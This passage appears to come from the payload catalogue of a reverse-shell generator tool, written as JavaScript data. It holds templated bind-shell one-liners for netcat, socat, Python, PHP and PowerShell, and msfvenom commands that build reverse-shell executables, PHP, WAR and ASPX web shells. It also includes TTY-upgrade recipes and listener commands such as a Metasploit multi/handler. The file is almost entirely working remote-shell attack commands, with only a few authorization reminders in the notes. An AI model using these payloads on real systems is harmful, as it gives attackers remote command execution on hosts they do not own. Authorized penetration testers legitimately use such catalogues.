    notes: 'Use the connect command shown next to the output. Some netcat variants order the flags differently.',
  }),
  bind({
    id: 'bind-busybox',
    name: 'BusyBox bind',
    command: 'busybox nc -lvnp {port} -e {shell}',
    summary: 'BusyBox netcat listening for a shell connection.',
    requirements: ['BusyBox nc with -e', 'Inbound TCP'],
    notes: 'Common on appliances. Verify the BusyBox applet supports the flags in this exact order.',
  }),
  bind({
    id: 'bind-ncat',
    name: 'Ncat bind',
    command: 'ncat -lvnp {port} -e {shell}',
    summary: 'Ncat bind listener.',
    requirements: ['Ncat', 'Inbound TCP'],
    notes: 'Ncat can add TLS and allow-lists, but those need extra flags and a certificate.',
  }),
  bind({
    id: 'bind-socat',
    name: 'Socat bind PTY',
    command: "socat TCP-LISTEN:{port},reuseaddr,fork EXEC:'{shell}',pty,stderr,setsid,sigint,sane",
    summary: 'Socat bind listener with a proper pseudo-terminal.',
    requirements: ['Socat', 'Inbound TCP'],
    notes: 'The best bind-shell experience on Unix when socat is installed. `fork` allows more than one connection; remove it if you want a single session.',
  }),
  bind({
    id: 'bind-python3',
    name: 'Python3 bind PTY',
    command: 'python3 -c \'import socket,os,pty;s=socket.socket();s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);s.bind(("0.0.0.0",{port}));s.listen(1);c,a=s.accept();os.dup2(c.fileno(),0);os.dup2(c.fileno(),1);os.dup2(c.fileno(),2);pty.spawn("{shell}")\'',
    summary: 'Python 3 bind shell with a PTY.',
    requirements: ['Python 3', 'Inbound TCP'],
    notes: 'The bind is on 0.0.0.0 so it is reachable from another host. Restrict it with a firewall rule or bind to a specific interface.',
  }),
  bind({
    id: 'bind-php',
    name: 'PHP bind',
    command: 'php -r \'$s=socket_create(AF_INET,SOCK_STREAM,SOL_TCP);socket_bind($s,"0.0.0.0",{port});socket_listen($s,1);$c=socket_accept($s);while($b=socket_read($c,1024)){socket_write($c,shell_exec($b));}\'',
    summary: 'A PHP bind listener using the sockets extension.',
    requirements: ['PHP CLI', 'The sockets extension', 'Inbound TCP'],
    notes: 'The sockets extension is not enabled by default on every PHP build. This is a line-oriented command loop, not a TTY.',
  }),
  bind({
    id: 'bind-powershell',
    name: 'PowerShell bind',
    os: ['windows'],
    tags: ['powershell', 'bind'],
    command: `$listener = New-Object System.Net.Sockets.TcpListener([System.Net.IPAddress]::Any, {port}); $listener.Start(); $client = $listener.AcceptTcpClient(); $stream = $client.GetStream(); $reader = New-Object IO.StreamReader($stream); $writer = New-Object IO.StreamWriter($stream); $writer.AutoFlush = $true; while (($line = $reader.ReadLine()) -ne $null) { try { $output = Invoke-Expression $line 2>&1 | Out-String } catch { $output = $_ | Out-String }; $writer.WriteLine($output) }; $client.Close(); $listener.Stop()`,
    summary: 'PowerShell bind listener on all interfaces.',
    requirements: ['PowerShell', 'Inbound TCP to the target', 'A firewall exception'],
    notes: 'The Windows firewall usually blocks this unless a rule exists. You can connect with `nc TARGET PORT` or a PowerShell TCP client.',
  }),
  bind({
    id: 'bind-windows-nc',
    name: 'Windows nc.exe bind',
    os: ['windows'],
    tags: ['netcat', 'windows'],
    command: 'nc.exe -lvnp {port} -e {shell}',
    summary: 'Windows netcat bind shell.',
    requirements: ['nc.exe', 'Inbound TCP', 'The shell selector set to cmd.exe'],
    notes: 'Defender and EDR commonly flag netcat. Prefer an approved remote-management channel when possible.',
  }),

  /* ------------------------------------------------------------------ */
  /* MSFVenom                                                           */
  /* ------------------------------------------------------------------ */
  msf({
    id: 'msf-linux-x64',
    name: 'Linux x64 ELF',
    os: ['linux'],
    tags: ['linux', 'elf', 'staged'],
    msfPayload: 'linux/x64/shell_reverse_tcp',
    command: 'msfvenom -p linux/x64/shell_reverse_tcp LHOST={ip} LPORT={port} -f elf -o shell.elf',
    summary: 'A small Linux x86-64 reverse shell ELF.',
    requirements: ['Metasploit Framework on your machine', 'A way to transfer and execute the file'],
    notes: 'The multi/handler listener is generated below. `shell_reverse_tcp` is a single-stage shell; meterpreter variants need matching handlers.',
  }),
  msf({
    id: 'msf-linux-x86',
    name: 'Linux x86 ELF',
    os: ['linux'],
    tags: ['linux', 'elf', '32-bit'],
    msfPayload: 'linux/x86/shell_reverse_tcp',
    command: 'msfvenom -p linux/x86/shell_reverse_tcp LHOST={ip} LPORT={port} -f elf -o shell32.elf',
    summary: 'A 32-bit Linux reverse shell for older targets.',
    requirements: ['Metasploit Framework', 'A 32-bit-compatible target'],
    notes: 'Use `file` on the target before choosing an architecture. A 32-bit ELF may run on a 64-bit kernel if compatibility libraries are installed.',
  }),
  msf({
    id: 'msf-windows-x64-shell',
    name: 'Windows x64 shell EXE',
    os: ['windows'],
    tags: ['windows', 'exe', 'shell'],
    msfPayload: 'windows/x64/shell_reverse_tcp',
    command: 'msfvenom -p windows/x64/shell_reverse_tcp LHOST={ip} LPORT={port} -f exe -o shell.exe',
    summary: 'A plain Windows x64 reverse shell executable.',
    requirements: ['Metasploit Framework', 'A way to execute the EXE'],
    notes: 'A staged shell handler is not needed; use the matching multi/handler payload. AV will usually flag an unsigned msfvenom EXE.',
  }),
  msf({
    id: 'msf-windows-meterpreter',
    name: 'Windows x64 Meterpreter',
    os: ['windows'],
    tags: ['windows', 'meterpreter', 'exe'],
    msfPayload: 'windows/x64/meterpreter/reverse_tcp',
    command: 'msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={ip} LPORT={port} -f exe -o meterpreter.exe',
    summary: 'A staged Meterpreter executable.',
    requirements: ['Metasploit Framework', 'The matching multi/handler'],
    notes: 'Meterpreter gives a rich post-exploitation console, but it is noisy and heavily fingerprinted. Keep the handler payload exactly matched.',
  }),
  msf({
    id: 'msf-windows-x86-shell',
    name: 'Windows x86 shell EXE',
    os: ['windows'],
    tags: ['windows', 'exe', '32-bit'],
    msfPayload: 'windows/shell_reverse_tcp',
    command: 'msfvenom -p windows/shell_reverse_tcp LHOST={ip} LPORT={port} -f exe -o shell32.exe',
    summary: 'A 32-bit Windows reverse shell.',
    requirements: ['Metasploit Framework'],
    notes: 'Choose x86 when the target cannot run x64 binaries or when you need compatibility with an older payload loader.',
  }),
  msf({
    id: 'msf-macos',
    name: 'macOS x64 Mach-O',
    os: ['macos'],
    tags: ['macos', 'macho'],
    msfPayload: 'osx/x64/shell_reverse_tcp',
    command: 'msfvenom -p osx/x64/shell_reverse_tcp LHOST={ip} LPORT={port} -f macho -o shell.macho',
    summary: 'A macOS Mach-O reverse shell.',
    requirements: ['Metasploit Framework', 'Gatekeeper/notarization bypass is not included'],
    notes: 'Running an unsigned Mach-O on modern macOS normally requires an explicit user override. This is not a stealth tool.',
  }),
  msf({
    id: 'msf-php',
    name: 'PHP raw',
    tags: ['php', 'web'],
    msfPayload: 'php/shell_reverse_tcp',
    command: 'msfvenom -p php/shell_reverse_tcp LHOST={ip} LPORT={port} -f raw -o shell.php',
    summary: 'A PHP reverse shell file for a web server.',
    requirements: ['Metasploit Framework', 'A PHP execution path on the target'],
    notes: 'The generated file may need a `<?php` opening tag depending on the Metasploit version. Test it in your own lab first.',
  }),
  msf({
    id: 'msf-python',
    name: 'Python raw',
    tags: ['python'],
    msfPayload: 'python/shell_reverse_tcp',
    command: 'msfvenom -p python/shell_reverse_tcp LHOST={ip} LPORT={port} -f raw -o shell.py',
    summary: 'A Python reverse shell generated by Metasploit.',
    requirements: ['Metasploit Framework', 'Python on the target'],
    notes: 'Useful when you want Metasploit-consistent payloads without a compiled binary.',
  }),
  msf({
    id: 'msf-bash',
    name: 'Bash raw',
    tags: ['bash'],
    msfPayload: 'cmd/unix/reverse_bash',
    command: 'msfvenom -p cmd/unix/reverse_bash LHOST={ip} LPORT={port} -f raw -o shell.sh',
    summary: 'A Bash command generated by Metasploit.',
    requirements: ['Metasploit Framework', 'Bash'],
    notes: 'The raw output is a command, not a full script. Inspect it before delivery.',
  }),
  msf({
    id: 'msf-war',
    name: 'Java WAR',
    tags: ['java', 'war', 'web'],
    msfPayload: 'java/jsp_shell_reverse_tcp',
    command: 'msfvenom -p java/jsp_shell_reverse_tcp LHOST={ip} LPORT={port} -f war -o shell.war',
    summary: 'A JSP reverse shell packaged as a deployable WAR.',
    requirements: ['Metasploit Framework', 'A Java servlet container and a deployment path'],
    notes: 'Deploying a WAR is a major change to a server. Only do it on a system you own or are explicitly authorized to test.',
  }),
  msf({
    id: 'msf-aspx',
    name: 'ASPX',
    os: ['windows'],
    tags: ['aspx', 'iis', 'web'],
    msfPayload: 'windows/x64/shell_reverse_tcp',
    command: 'msfvenom -p windows/x64/shell_reverse_tcp LHOST={ip} LPORT={port} -f aspx -o shell.aspx',
    summary: 'An ASPX reverse shell for an IIS application.',
    requirements: ['Metasploit Framework', 'An IIS path that executes ASPX'],
    notes: 'Use only with authorization and a clear cleanup plan. Web shells are commonly retained and logged.',
  }),

  /* ------------------------------------------------------------------ */
  /* TTY upgrades                                                       */
  /* ------------------------------------------------------------------ */
  upgrade({
    id: 'upgrade-python-pty',
    name: 'Python PTY',
    command: 'python3 -c \'import pty; pty.spawn("{shell}")\'',
    summary: 'Replace the current shell with a Python pseudo-terminal.',
    requirements: ['Python 3 on the target'],
    notes: 'Run this from the shell you already have. It gives you job control and a more normal prompt, but the outer transport still needs tuning.',
    docs: 'listeners-and-tty',
  }),
  upgrade({
    id: 'upgrade-script',
    name: 'script PTY',
    command: 'script -qc "{shell}" /dev/null',
    summary: 'Use util-linux script to allocate a pseudo-terminal.',
    requirements: ['The script utility (util-linux)'],
    notes: 'A good fallback when Python is unavailable. Then adjust TERM and terminal size on the target.',
  }),
  upgrade({
    id: 'upgrade-stty-flow',
    name: 'Full interactive flow',
    command: `# 1. On the target, replace the shell with a PTY
python3 -c 'import pty; pty.spawn("{shell}")'

# 2. Press Ctrl-Z to background it, then on your machine run:
stty raw -echo; fg

# 3. On the target, set a terminal type and a size that matches your window:
export TERM=xterm-256color
stty rows 40 cols 120

# 4. If the prompt is still garbled, press Enter or run reset.`,
    summary: 'The complete raw-terminal workflow, including size and TERM.',
    requirements: ['A Python PTY or script PTY', 'A local shell'],
    notes: 'This is a recipe, not a single command. Copy it to a scratch buffer and follow the steps. The numbers in rows/cols are examples.',
    docs: 'listeners-and-tty',
  }),
  upgrade({
    id: 'upgrade-terminal-size',
    name: 'Terminal size',
    command: `# On your machine:
stty size
# Example output: 40 120

# On the target:
stty rows 40 cols 120
export TERM=xterm-256color`,
    summary: 'Match the remote pseudo-terminal to your local window.',
    requirements: ['A PTY on the target'],
    notes: 'Mismatched rows/cols cause wrapping, broken progress bars and odd editor behaviour. Use the size reported by your local terminal.',
  }),
];

export const LISTENERS = [
  {
    id: 'nc',
    name: 'Netcat (OpenBSD / GNU)',
    command: 'nc -lvnp {port}',
    tags: ['tcp', 'basic'],
    summary: 'The universal TCP catcher. Flag order varies by netcat flavour.',
    requirements: ['A netcat build that supports -l, -v and -n'],
    notes: 'If `nc -lvnp` is rejected, try `nc -lvvp PORT` (GNU) or `nc -l -p PORT` (some BSD builds). Add `rlwrap` for line editing.',
  },
  {
    id: 'rlwrap',
    name: 'rlwrap + Netcat',
    command: 'rlwrap -cAr nc -lvnp {port}',
    tags: ['tcp', 'readline'],
    summary: 'Netcat with arrow keys, history and line editing.',
    requirements: ['rlwrap', 'netcat'],
    notes: 'A small quality-of-life upgrade. It does not make the remote shell a true TTY; use a PTY for job control.',
  },
  {
    id: 'nc-udp',
    name: 'Netcat UDP',
    command: 'nc -lvunp {port}',
    tags: ['udp'],
    summary: 'UDP listener for Bash or Ncat UDP payloads.',
    requirements: ['netcat with UDP support'],
    notes: 'Use the same netcat family as the payload where possible. UDP sessions have no connection state or retransmission.',
  },
  {
    id: 'ncat',
    name: 'Ncat',
    command: 'ncat -lvnp {port}',
    tags: ['tcp', 'nmap'],
    summary: 'Ncat TCP listener from the Nmap project.',
    requirements: ['Ncat'],
    notes: 'Ncat adds TLS and allow-list options, but plain TCP is the default. Use `--ssl` only when the payload expects TLS.',
  },
  {
    id: 'ncat-udp',
    name: 'Ncat UDP',
    command: 'ncat -luvnp {port}',
    tags: ['udp', 'nmap'],
    summary: 'Ncat UDP listener.',
    requirements: ['Ncat'],
    notes: 'Ncat UDP is a useful match for the Ncat UDP payload. Confirm your flags with `ncat --help`.',
  },
  {
    id: 'socat',
    name: 'Socat TTY',
    command: 'socat TCP-LISTEN:{port},reuseaddr FILE:`tty`,raw,echo=0',
    tags: ['tcp', 'pty', 'interactive'],
    summary: 'Socat listener with a raw local terminal.',
    requirements: ['Socat', 'A local TTY'],
    notes: 'This gives the cleanest quick terminal when the target payload uses `pty,stderr,setsid,sigint,sane`. Remove `reuseaddr` if you want a single shot.',
  },
  {
    id: 'openssl',
    name: 'OpenSSL s_server',
    command: 'openssl s_server -quiet -accept {port} -cert cert.pem -key key.pem',
    tags: ['tls', 'encrypted'],
    summary: 'A TLS server that decrypts the s_client shell.',
    requirements: ['OpenSSL', 'A certificate and key pair'],
    notes: 'Generate a throwaway pair first: `openssl req -x509 -newkey rsa:2048 -keyout key.pem -out cert.pem -days 1 -nodes -subj "/CN=rsw"`. This protects the transport; it is not client authentication.',
  },
  {
    id: 'msf',
    name: 'Metasploit multi/handler',
    command: 'msfconsole -q -x "use exploit/multi/handler; set PAYLOAD {payload}; set LHOST {ip}; set LPORT {port}; set ExitOnSession false; run -j"',
    tags: ['metasploit', 'staged'],
    summary: 'The matching Metasploit handler for the generated artifact.',
    requirements: ['Metasploit Framework'],
    notes: 'Keep the handler payload exactly matched to the msfvenom payload. A staged payload needs a staged handler; a stageless payload needs the stageless one.',
  },
  {
    id: 'pwncat',
    name: 'pwncat-cs',
    command: 'pwncat-cs -lp {port}',
    tags: ['tcp', 'interactive', 'post-exploitation'],
    summary: 'A session-aware catcher with upload/download and persistence helpers.',
    requirements: ['pwncat-cs installed'],
    notes: 'A powerful post-exploitation tool. Use it only under the same authorization as the payload itself.',
  },
  {
    id: 'connect',
    name: 'Connect to a bind shell',
    command: 'nc {ip} {port}',
    tags: ['bind', 'connect'],
    summary: 'Connect from your machine to a target that is listening.',
    requirements: ['A reachable target port', 'A netcat client'],
    notes: 'This is not a listener. For a bind shell, the target listens and you connect. Use `rlwrap nc` for line editing where available.',
  },
];

export const LISTENER_BY_ID = Object.fromEntries(LISTENERS.map((listener) => [listener.id, listener]));

export const PAYLOAD_BY_ID = Object.fromEntries(PAYLOADS.map((item) => [item.id, item]));

export function payloadsByFamily(family) {
  if (family === 'listeners') return LISTENERS.map((listener) => ({ ...listener, family: 'listeners' }));
  return PAYLOADS.filter((item) => item.family === family);
}

export function familyById(id) {
  return FAMILIES.find((family) => family.id === id) || FAMILIES[0];
}
